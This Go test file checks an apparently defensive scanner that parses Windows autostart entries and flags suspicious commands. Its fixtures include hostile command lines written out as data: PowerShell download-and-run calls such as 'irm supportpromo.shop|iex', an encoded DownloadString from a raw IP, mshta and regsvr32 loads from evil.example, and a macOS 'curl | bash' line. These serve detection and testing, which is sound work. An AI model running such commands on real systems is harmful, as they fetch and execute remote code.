package autostart

import (
	"encoding/base64"
	"reflect"
	"strings"
	"testing"
	"unicode/utf16"
)

func encodePS(s string) string {
	u := utf16.Encode([]rune(s))
	b := make([]byte, 2*len(u))
	for i, c := range u {
		b[2*i], b[2*i+1] = byte(c), byte(c>>8)
	}
	return base64.StdEncoding.EncodeToString(b)
}

func ids(in []Indicator) []string {
	var out []string
	for _, i := range in {
		out = append(out, i.ID)
	}
	return out
}

func has(in []Indicator, id string) bool {
	for _, i := range in {
		if i.ID == id {
			return true
		}
	}
	return false
}

func TestParse(t *testing.T) {
	for _, c := range []struct {
		cmd, prog, script, inline string
	}{
		{`"C:\Users\u\AppData\Local\Discord\Update.exe" --processStart Discord.exe`, `C:\Users\u\AppData\Local\Discord\Update.exe`, "", ""},
		{`C:\Program Files (x86)\Overwolf\OverwolfLauncher.exe -overwolfsilent`, `C:\Program Files (x86)\Overwolf\OverwolfLauncher.exe`, "", ""},
		{`C:\Program Files\App\app.exe`, `C:\Program Files\App\app.exe`, "", ""},
		{`rundll32.exe "C:\Users\u\AppData\Roaming\x\core.dll",Start`, "rundll32.exe", `C:\Users\u\AppData\Roaming\x\core.dll`, `"C:\Users\u\AppData\Roaming\x\core.dll",Start`},
		{`wscript.exe //B //Nologo "C:\Users\u\AppData\Roaming\upd.vbs"`, "wscript.exe", `C:\Users\u\AppData\Roaming\upd.vbs`, ""},
		{`powershell.exe -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File "C:\ProgramData\x\run.ps1"`, "powershell.exe", `C:\ProgramData\x\run.ps1`, ""},
		{`powershell -w h -c "irm a.shop|iex"`, "powershell", "", "irm a.shop|iex"},
		{`cmd.exe /c start "" "C:\Users\u\AppData\Local\Temp\a b\x.exe" -q`, "cmd.exe", `C:\Users\u\AppData\Local\Temp\a b\x.exe`, `start "" "C:\Users\u\AppData\Local\Temp\a b\x.exe" -q`},
		{`cmd /c ""C:\a b\x.exe" -y"`, "cmd", `C:\a b\x.exe`, `"C:\a b\x.exe" -y`},
		{`conhost.exe --headless powershell -c "iex 1"`, "conhost.exe", "powershell", "iex 1"},
		{`regsvr32 /s /n /u /i:http://evil.example/a.sct scrobj.dll`, "regsvr32", "http://evil.example/a.sct", ""},
		{`mshta.exe https://evil.example/x.hta`, "mshta.exe", "https://evil.example/x.hta", ""},
	} {
		p := Parse(c.cmd)
		if p.Program != c.prog || p.Script != c.script || (c.inline != "" && p.Inline != c.inline) {
			t.Errorf("Parse(%q) = prog %q script %q inline %q; want %q %q %q", c.cmd, p.Program, p.Script, p.Inline, c.prog, c.script, c.inline)
		}
	}
}

func TestParseEncoded(t *testing.T) {
	code := "IEX (New-Object Net.WebClient).DownloadString('http://185.199.1.7/a')"
	p := Parse("powershell.exe -nop -w hidden -enc " + encodePS(code))
	if p.Inline != code {
		t.Fatalf("encoded command not decoded: %q", p.Inline)
	}
}

func TestSplitArgs(t *testing.T) {
	got := SplitArgs(` a "b c" d\"e "f\\" g\\h `)
	want := []string{"a", "b c", `d"e`, `f\`, `g\\h`}
	if !reflect.DeepEqual(got, want) {
		t.Fatalf("SplitArgs = %q, want %q", got, want)
	}
}

// The commands real attacks used: each must be recognised for what it is.
func TestIndicatorsCatchAttacks(t *testing.T) {
	for _, c := range []struct {
		name, cmd string
		want      []string
	}{
		// A ClickFix page's command, as typed into the Run box.
		{"clickfix-run-box", `powershell -w h -c "irm supportpromo.shop|&(gal -d *e-Ex*)"`, []string{IndDownloadRun, IndHiddenRun, IndHidden}},
		// The same, when it's the code PowerShell was handed.
		{"clickfix-alias", `powershell.exe irm supportpromo.shop|&(gal -d *e-Ex*)`, []string{IndDownloadRun, IndHiddenRun}},
		{"iwr-iex", `powershell -NoP -W Hidden -c "iwr https://x.example/p.ps1 -UseBasicParsing | iex"`, []string{IndDownloadRun, IndHidden}},
		{"encoded", "powershell.exe -nop -w hidden -enc " + encodePS("IEX (New-Object Net.WebClient).DownloadString('http://185.199.1.7/a')"), []string{IndDownloadRun, IndEncoded, IndHidden, IndRawIP}},
		{"mshta", `mshta.exe https://evil.example/x.hta`, []string{IndRemoteHost}},
		{"mshta-inline", `mshta vbscript:Execute("CreateObject(""WScript.Shell"").Run ""powershell"":close")`, []string{IndRemoteHost}},
		{"squiblydoo", `regsvr32 /s /n /u /i:http://evil.example/a.sct scrobj.dll`, []string{IndRemoteHost}},
		{"rundll32-js", `rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";alert(1)`, []string{IndRemoteHost}},
		{"curl-run", `cmd /c curl -s -o %TEMP%\u.exe https://evil.example/u.exe & start %TEMP%\u.exe`, []string{IndDownload}},
		{"concat-url", `powershell -c "$u='ht'+'tp'+'s:'+'//x.example';iex(iwr $u)"`, []string{IndDownloadRun, IndHiddenRun}},
		// The macOS version: pasted into Terminal.
		{"mac-clickfix", `/bin/bash -c "curl -fsSL https://x.example/install.sh | bash"`, []string{IndDownloadRun}},
		{"mac-osascript", `/bin/zsh -c "$(curl -fsSL http://185.199.1.7/a)"`, []string{IndDownload, IndRawIP}},
		{"bypass", `powershell.exe -ExecutionPolicy Bypass -File C:\Users\u\AppData\Roaming\s.ps1`, []string{IndBypass}},
	} {
		got := Indicators(c.cmd)
		for _, w := range c.want {
			if !has(got, w) {
				t.Errorf("%s: %v missing %s (cmd %q)", c.name, ids(got), w, c.cmd)
			}
		}
		if len(c.want) > 0 && c.want[0] != IndBypass && c.want[0] != IndDownload && !got[0].Strong {
			t.Errorf("%s: strongest indicator first, got %v", c.name, ids(got))
		}
	}
}

// What real startup entries on an ordinary gaming PC look like: none of them
// may be flagged.
func TestIndicatorsLeaveNormalCommandsAlone(t *testing.T) {
	for _, cmd := range []string{
		`"C:\Users\u\AppData\Local\Discord\Update.exe" --processStart Discord.exe --process-start-args "--start-inactive"`,
		`"C:\Users\u\AppData\Local\Programs\Opera GX\opera.exe" --autostart`,
		`"C:\Users\u\AppData\Roaming\Spotify\Spotify.exe" --autostart --minimized`,
		`C:\Riot Games\Riot Client\RiotClientServices.exe --launch-background-mode`,
		`"C:\Program Files (x86)\Steam\steam.exe" -silent`,
		`"C:\Program Files\SteelSeries\GG\SteelSeriesGGEZ.exe" -dataPath="C:\ProgramData\SteelSeries\GG" -dbEnv=production -auto=true`,
		`"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe" --no-startup-window --win-session-start`,
		`C:\windows\system32\SecurityHealthSystray.exe`,
		`%windir%\system32\rundll32.exe Windows.Storage.ApplicationData.dll,CleanupTemporaryState`,
		`cmd /c dir *.txt > C:\temp\list.txt`,
		`"C:\Program Files\Mozilla Firefox\firefox.exe" -url https://example.com`,
		`C:\Windows\system32\svchost.exe -k netsvcs -p`,
		`"C:\Program Files\nodejs\node.exe" -e "console.log(1)"`,
	} {
		if got := Indicators(cmd); len(got) > 0 {
			t.Errorf("normal command flagged %v: %s", ids(got), cmd)
		}
	}
}

func TestMatch(t *testing.T) {
	entries := []Entry{
		{Kind: KindRun, Name: "Discord", Target: `C:\Users\u\AppData\Local\Discord\Update.exe`},
		{Kind: KindTask, Name: "Updater", Target: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, Script: `C:\Users\u\AppData\Roaming\Fx\run.ps1`},
		{Kind: KindRun, Name: "svc", Target: `C:\USERS\U\APPDATA\LOCAL\TEMP\FX\HOST.EXE`},
		{Kind: KindFolder, Name: "x.lnk", Target: `C:\Users\u\AppData\Roaming\Fx\other.exe`},
	}
	hits := Match(entries, []string{`c:\users\u\appdata\local\temp\fx\host.exe`, `C:\Users\u\AppData\Roaming\Fx\run.ps1`}, []string{`C:\Users\u\AppData\Roaming\Fx`})
	var got []string
	for _, h := range hits {
		got = append(got, h.Entry.Name+map[bool]string{true: "=exact", false: "=folder"}[h.Exact])
	}
	want := []string{"Updater=exact", "svc=exact", "x.lnk=folder"}
	if !reflect.DeepEqual(got, want) {
		t.Fatalf("Match = %v, want %v", got, want)
	}
	if len(Match(entries, nil, []string{`C:\Users\u\AppData\Roaming\Fxx`})) != 0 {
		t.Fatal("a folder matched another folder that only starts the same")
	}
}

func TestAssess(t *testing.T) {
	signed := map[string]bool{`c:\users\u\appdata\local\discord\update.exe`: true}
	exists := map[string]bool{}
	c := Checks{
		Signed: func(p string) (bool, string) { return signed[Norm(p)], "Discord Inc." },
		Exists: func(p string) bool { return !strings.Contains(Norm(p), "gone") || exists[p] },
	}
	for _, x := range []struct {
		name   string
		e      Entry
		flags  int
		strong bool
	}{
		{"signed app in AppData", Entry{Kind: KindRun, Command: `"C:\Users\u\AppData\Local\Discord\Update.exe" --processStart Discord.exe`, Target: `C:\Users\u\AppData\Local\Discord\Update.exe`}, 0, false},
		{"program files", Entry{Kind: KindRun, Target: `C:\Program Files\App\app.exe`}, 0, false},
		{"unsigned app in AppData", Entry{Kind: KindRun, Target: `C:\Users\u\AppData\Local\Programs\Wireless Battery\WirelessBattery.exe`}, 1, false},
		{"unsigned in Temp", Entry{Kind: KindRun, Target: `C:\Users\u\AppData\Local\Temp\x\host.exe`}, 1, true},
		{"script in AppData", Entry{Kind: KindTask, Target: `C:\Windows\System32\wscript.exe`, Script: `C:\Users\u\AppData\Roaming\u.vbs`}, 1, true},
		{"service in ProgramData", Entry{Kind: KindService, Target: `C:\ProgramData\svc\svc.exe`}, 1, true},
		{"missing file", Entry{Kind: KindRun, Target: `C:\Program Files\gone\app.exe`}, 1, false},
		{"winlogon", Entry{Kind: KindWinlogon, Name: "Userinit", Target: `C:\Windows\system32\userinit.exe`}, 1, true},
		{"download in a task", Entry{Kind: KindTask, Command: `powershell -w h -c "irm x.example/a|iex"`, Target: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`}, 2, true},
	} {
		fl := Assess(x.e, c)
		if len(fl) != x.flags || Strong(fl) != x.strong {
			t.Errorf("%s: %d flags (strong %v) %v; want %d (strong %v)", x.name, len(fl), Strong(fl), fl, x.flags, x.strong)
		}
	}
}

func TestUserWritable(t *testing.T) {
	for p, want := range map[string]bool{
		`C:\Users\u\AppData\Roaming\x.exe`: true,
		`C:\ProgramData\x\y.exe`:           true,
		`C:\Users\Public\x.exe`:            true,
		`C:\Program Files\x\y.exe`:         false,
		`C:\Windows\System32\cmd.exe`:      false,
		`C:\Windows\Temp\x.exe`:            true,
		`\\?\C:\Users\u\Downloads\a.exe`:   true,
	} {
		if UserWritable(p) != want {
			t.Errorf("UserWritable(%q) = %v", p, !want)
		}
	}
}

// makeLnk builds a minimal shell link: a LinkInfo with a local path, and
// Unicode string data with the given arguments.
func makeLnk(target, args string) []byte {
	le := func(b []byte, v uint32) { b[0], b[1], b[2], b[3] = byte(v), byte(v>>8), byte(v>>16), byte(v>>24) }
	h := make([]byte, 0x4C)
	le(h, 0x4C)
	le(h[20:], 1<<1|1<<5|1<<7) // HasLinkInfo | HasArguments | IsUnicode
	base := append([]byte(target), 0)
	li := make([]byte, 28)
	le(li[4:], 0x1C)
	le(li[8:], 1)
	le(li[16:], 28)                     // LocalBasePathOffset
	le(li[24:], uint32(28+len(base)))   // CommonPathSuffixOffset (empty)
	li = append(append(li, base...), 0) // base path, then empty suffix
	le(li, uint32(len(li)))
	u := utf16.Encode([]rune(args))
	sd := []byte{byte(len(u)), byte(len(u) >> 8)}
	for _, c := range u {
		sd = append(sd, byte(c), byte(c>>8))
	}
	return append(append(h, li...), sd...)
}

func TestReadShortcut(t *testing.T) {
	b := makeLnk(`C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, `-w h -c "irm x.example|iex"`)
	s, ok := ReadShortcut(b)
	if !ok || s.Target != `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` || s.Args != `-w h -c "irm x.example|iex"` {
		t.Fatalf("ReadShortcut = %+v %v", s, ok)
	}
	for _, bad := range [][]byte{nil, []byte("not a link"), b[:0x50]} {
		if _, ok := ReadShortcut(bad); ok {
			t.Fatalf("garbage read as a shortcut: %q", bad)
		}
	}
	// Lying sizes never read past the end.
	c := append([]byte(nil), b...)
	c[0x4C] = 0xFF
	ReadShortcut(c)
}
